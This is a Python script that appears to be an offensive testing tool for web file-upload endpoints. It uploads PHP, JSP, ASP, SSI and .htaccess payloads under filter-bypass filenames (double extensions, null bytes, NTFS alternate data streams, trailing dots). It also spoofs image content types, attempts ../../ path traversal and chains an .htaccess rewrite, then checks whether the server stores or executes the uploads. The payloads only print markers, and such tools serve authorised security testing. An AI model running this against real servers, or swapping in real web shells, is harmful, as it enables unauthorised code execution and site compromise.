#!/usr/bin/env python3
import argparse
import json
import mimetypes
import re
import secrets
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

PHP = {"php", "php3", "php4", "php5", "php7", "phtml", "phar", "pht", "pgif", "inc"}
PATH_KEYS = ("path", "url", "file", "filename", "file_path", "filepath", "location", "link", "name", "uri", "src", "saved_as", "stored_as")
ACTIVE_TYPES = ("text/html", "image/svg+xml", "application/xhtml", "text/xml", "application/xml")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def context(verify):
    ctx = ssl.create_default_context()
    if not verify:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    return ctx


def send(method, url, headers, body, timeout, verify):
    opener = urllib.request.build_opener(NoRedirect, urllib.request.HTTPSHandler(context=context(verify)))
    request = urllib.request.Request(url, data=body, headers=dict(headers), method=method)
    try:
        with opener.open(request, timeout=timeout) as response:
            return response.status, response.headers.get("Content-Type", ""), response.read()
    except urllib.error.HTTPError as error:
        return error.code, error.headers.get("Content-Type", ""), error.read()
    except (urllib.error.URLError, OSError) as error:
        return 0, "", str(error).encode()


def content_for(filename, nonce):
    ext = filename.lower().rsplit(".", 1)[-1] if "." in filename else ""
    marker = "UPLOADPROBE-" + nonce
    if ext in PHP:
        return "<?php echo '%s'; ?>" % marker
    if ext in ("jsp", "jspx"):
        return '<%% out.print("%s"); %%>' % marker
    if ext in ("asp", "aspx", "asmx", "asa", "cer", "cdx"):
        return '<%%= "%s" %%>' % marker
    if ext == "svg":
        return "<svg xmlns='http://www.w3.org/2000/svg'><script>document.title='%s'</script></svg>" % marker
    if ext in ("html", "htm", "xhtml"):
        return "<html><body>%s<script>alert(1)</script></body></html>" % marker
    if ext == "shtml":
        return "<!--#exec cmd=\"echo %s\" -->%s" % (marker, marker)
    if ext == "htaccess":
        return "AddType application/x-httpd-php .uploadprobe\n"
    if ext in ("pl", "cgi"):
        return '#!/usr/bin/perl\nprint "%s\\n";\n' % marker
    return marker + "\n"


def multipart(fields, field, filename, content, content_type, boundary):
    parts = []
    for name, value in fields:
        parts.append(('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n' % (boundary, name, value)).encode())
    parts.append(('--%s\r\nContent-Disposition: form-data; name="%s"; filename="' % (boundary, field)).encode() + filename.encode()
                 + ('"\r\nContent-Type: %s\r\n\r\n' % content_type).encode() + content + b"\r\n")
    parts.append(("--%s--\r\n" % boundary).encode())
    return b"".join(parts)


def detected_paths(payload):
    found = []
    if isinstance(payload, dict):
        for key, value in payload.items():
            if isinstance(value, str) and (key.lower() in PATH_KEYS or key.lower().endswith(("_path", "_url", "_name", "_file", "name"))):
                found.append(value)
            elif isinstance(value, (dict, list)):
                found.extend(detected_paths(value))
    elif isinstance(payload, list):
        for item in payload:
            found.extend(detected_paths(item))
    return [item for item in found if "/" in item or re.search(r"\.[A-Za-z0-9]{1,8}$", item)]


def raw_tag(filename):
    ext = filename.lower().rsplit(".", 1)[-1]
    if ext in PHP:
        return "<?php"
    if ext in ("jsp", "jspx", "asp", "aspx", "asmx", "asa", "cer", "cdx"):
        return "<%"
    if ext == "shtml":
        return "<!--"
    return ""


def variants(stem, ext):
    mixed = ext[:1] + ext[1:].upper() if len(ext) > 1 else ext.upper()
    return [("plain", stem + "." + ext), ("double", stem + "." + ext + ".jpg"), ("trailing-dot", stem + "." + ext + "."),
            ("upper", stem + "." + ext.upper()), ("mixed", stem + "." + mixed), ("space", stem + "." + ext + " .jpg"),
            ("semicolon", stem + "." + ext + ";.jpg"), ("ads", stem + "." + ext + "::$DATA"), ("null-raw", stem + "." + ext + "\x00.jpg"),
            ("null-encoded", stem + "." + ext + "%00.jpg")]


parser = argparse.ArgumentParser(description="Upload files with executable extensions and filter-bypass filename spellings, then fetch them back to see whether they are stored, "
                                             "served as active content or executed by the server.")
parser.add_argument("--url", required=True, help="upload endpoint")
parser.add_argument("--field", default="file", help="multipart field that carries the file (default file)")
parser.add_argument("--extensions", default="php,php5,phtml,phar,jsp,aspx,svg,html,shtml,htaccess,txt", help="extensions uploaded with their plain name")
parser.add_argument("--variant-ext", default="php", help="extension used for the filename bypass spellings")
parser.add_argument("--variants", default="double,trailing-dot,upper,mixed,space,semicolon,ads,null-raw,null-encoded",
                    help="comma separated bypass spellings (see --help)")
parser.add_argument("--content-types", default="image/jpeg,image/png,application/octet-stream,text/plain", help="content types tried with --variant-ext")
parser.add_argument("--extra", action="append", default=[], help="additional form field NAME=VALUE, repeatable")
parser.add_argument("--header", action="append", default=[], help="request header 'Name: value', repeatable (cookies, CSRF tokens)")
parser.add_argument("--verify-format", help="URL template for fetching uploads: {name} filename, {stem} name without extension, {ext} extension, {path} path reported by the server")
parser.add_argument("--verify-header", action="append", default=[], help="header 'Name: value' for the fetch requests, repeatable")
parser.add_argument("--skip-chain", action="store_true", help="do not try the .htaccess follow-up")
parser.add_argument("--verify", action="store_true", help="enforce TLS certificate checks")
parser.add_argument("--timeout", type=float, default=15)
parser.add_argument("--delay", type=float, default=0.2, help="seconds between requests")
parser.add_argument("--json", action="store_true", help="print the report as JSON")
args = parser.parse_args()


def parse_headers(items):
    headers = []
    for item in items:
        if ":" in item:
            name, value = item.split(":", 1)
            headers.append((name.strip(), value.strip()))
    return headers


upload_headers = parse_headers(args.header)
verify_headers = parse_headers(args.verify_header)
fields = [tuple(item.split("=", 1)) if "=" in item else (item, "") for item in args.extra]
nonce = secrets.token_hex(5)
marker = "UPLOADPROBE-" + nonce
stem = "uploadprobe-" + nonce
report = {"target": args.url, "marker": marker, "uploads": [], "findings": []}


def upload(filename, content_type, content, label):
    time.sleep(args.delay)
    boundary = "----streetzupload" + secrets.token_hex(8)
    body = multipart(fields, args.field, filename, content, content_type, boundary)
    status, _, text = send("POST", args.url, upload_headers + [("Content-Type", "multipart/form-data; boundary=" + boundary)], body, args.timeout, args.verify)
    decoded = text.decode("utf-8", errors="replace")
    try:
        payload = json.loads(decoded)
    except ValueError:
        payload = None
    paths = detected_paths(payload) if payload is not None else re.findall(r"[\w./-]+\.[A-Za-z0-9]{1,8}", decoded)
    return {"label": label, "filename": filename, "content_type": content_type, "status": status, "reported_paths": paths[:3], "snippet": decoded[:200]}


def locate(entry):
    reported = entry["reported_paths"][0] if entry["reported_paths"] else ""
    if args.verify_format:
        base = entry["filename"].replace("%00", "").replace("\x00", "")
        name = base.rsplit("/", 1)[-1].rsplit("\\", 1)[-1]
        ext = name.rsplit(".", 1)[-1] if "." in name else ""
        return args.verify_format.format(name=name, stem=name.rsplit(".", 1)[0] if "." in name else name, ext=ext, path=reported), reported
    if reported.startswith("http"):
        return reported, reported
    if reported:
        return urllib.parse.urljoin(args.url, reported), reported
    clean = entry["filename"].replace("%00", "").replace("\x00", "").replace("::$DATA", "")
    return urllib.parse.urljoin(args.url, clean.rsplit("/", 1)[-1]), ""


def retrieve(entry):
    target, reported = locate(entry)
    target = urllib.parse.quote(target, safe=":/?#[]@!$&'()*+,;=%")
    time.sleep(args.delay)
    status, content_type, text = send("GET", target, verify_headers, None, args.timeout, args.verify)
    decoded = text.decode("utf-8", errors="replace")
    ext = entry["filename"].lower().rsplit(".", 1)[-1] if "." in entry["filename"] else ""
    tag = raw_tag(entry["filename"])
    has_marker = marker in decoded
    verdict = "not-retrieved"
    if status == 403:
        verdict = "forbidden"
    elif status == 200 and has_marker:
        if tag:
            verdict = "stored-raw" if tag in decoded else "executed"
        elif ext in ("svg", "html", "htm", "xhtml") and content_type.split(";")[0].strip().lower() in ACTIVE_TYPES:
            verdict = "stored-active"
        else:
            verdict = "stored"
    elif status == 200:
        verdict = "other-content"
    entry.update({"verify_url": target, "verify_status": status, "served_type": content_type, "verdict": verdict})
    return verdict


def record(entry):
    report["uploads"].append(entry)
    verdict = entry.get("verdict")
    if verdict == "executed":
        report["findings"].append("%s (%s): server-side code executed at %s" % (entry["label"], entry["filename"].replace("\x00", "%00(raw)"), entry["verify_url"]))
    elif verdict == "stored-active":
        report["findings"].append("%s (%s): active content stored and served as %s at %s (stored cross-site scripting)" % (
            entry["label"], entry["filename"], entry["served_type"], entry["verify_url"]))
    elif verdict in ("stored-raw", "stored"):
        report.setdefault(verdict, []).append("%s=%s" % (entry["label"], entry["verify_url"]))


def summarise_storage():
    for verdict, text in (("stored-raw", "files stored under executable names, not executed by this handler: "),
                          ("stored", "files stored and served back: ")):
        if report.get(verdict):
            report["findings"].append(text + ", ".join(report[verdict]))


wanted_variants = set(item for item in args.variants.split(",") if item)
for ext in [item.strip().lstrip(".") for item in args.extensions.split(",") if item.strip()]:
    filename = stem + "." + ext
    content_type = mimetypes.guess_type(filename)[0] or "application/octet-stream"
    entry = upload(filename, content_type, content_for(filename, nonce).encode(), "plain-" + ext)
    retrieve(entry)
    record(entry)
spellings = dict(variants(stem, args.variant_ext.lstrip(".")))
for label in [item for item in ("plain", "double", "trailing-dot", "upper", "mixed", "space", "semicolon", "ads", "null-raw", "null-encoded") if item in wanted_variants]:
    filename = spellings[label]
    content = content_for(stem + "." + args.variant_ext, nonce).encode()
    entry = upload(filename, mimetypes.guess_type(stem + "." + args.variant_ext)[0] or "application/octet-stream", content, "variant-" + label)
    retrieve(entry)
    record(entry)
for content_type in [item.strip() for item in args.content_types.split(",") if item.strip()]:
    content = content_for(stem + "." + args.variant_ext, nonce).encode()
    if content_type.startswith("image/"):
        content = b"GIF89a\n" + content
    entry = upload(stem + "." + args.variant_ext.lstrip("."), content_type, content, "type-" + content_type)
    retrieve(entry)
    record(entry)
traversal = "../../" + stem + ".txt"
entry = upload(traversal, "text/plain", (marker + "\n").encode(), "traversal")
entry["verdict"] = "traversal" if entry["status"] < 400 else "rejected"
report["uploads"].append(entry)
if entry["status"] < 400 and any(".." in path for path in entry["reported_paths"]):
    report["findings"].append("path traversal: the server kept the relative path %s" % entry["reported_paths"][0])
if not args.skip_chain:
    chain = any(item["label"] == "plain-htaccess" and item["status"] < 400 for item in report["uploads"])
    if chain:
        filename = stem + ".uploadprobe"
        entry = upload(filename, "text/plain", content_for(stem + ".php", nonce).encode(), "htaccess-chain")
        retrieve(entry)
        record(entry)
summarise_storage()
report.pop("stored-raw", None)
report.pop("stored", None)
if not report["findings"]:
    report["findings"].append("no upload stored or executed with %d attempts" % len(report["uploads"]))

if args.json:
    print(json.dumps(report, indent=2))
else:
    print("upload probe: %s (marker %s)" % (args.url, marker))
    for entry in report["uploads"]:
        print("  %-34s %-40s upload=%s fetch=%s %s" % (entry["label"], entry["filename"].replace("\x00", "%00(raw)")[:40], entry["status"],
                                                        entry.get("verify_status", "-"), entry.get("verdict", "")))
    print("findings:")
    for finding in report["findings"]:
        print("  - %s" % finding)
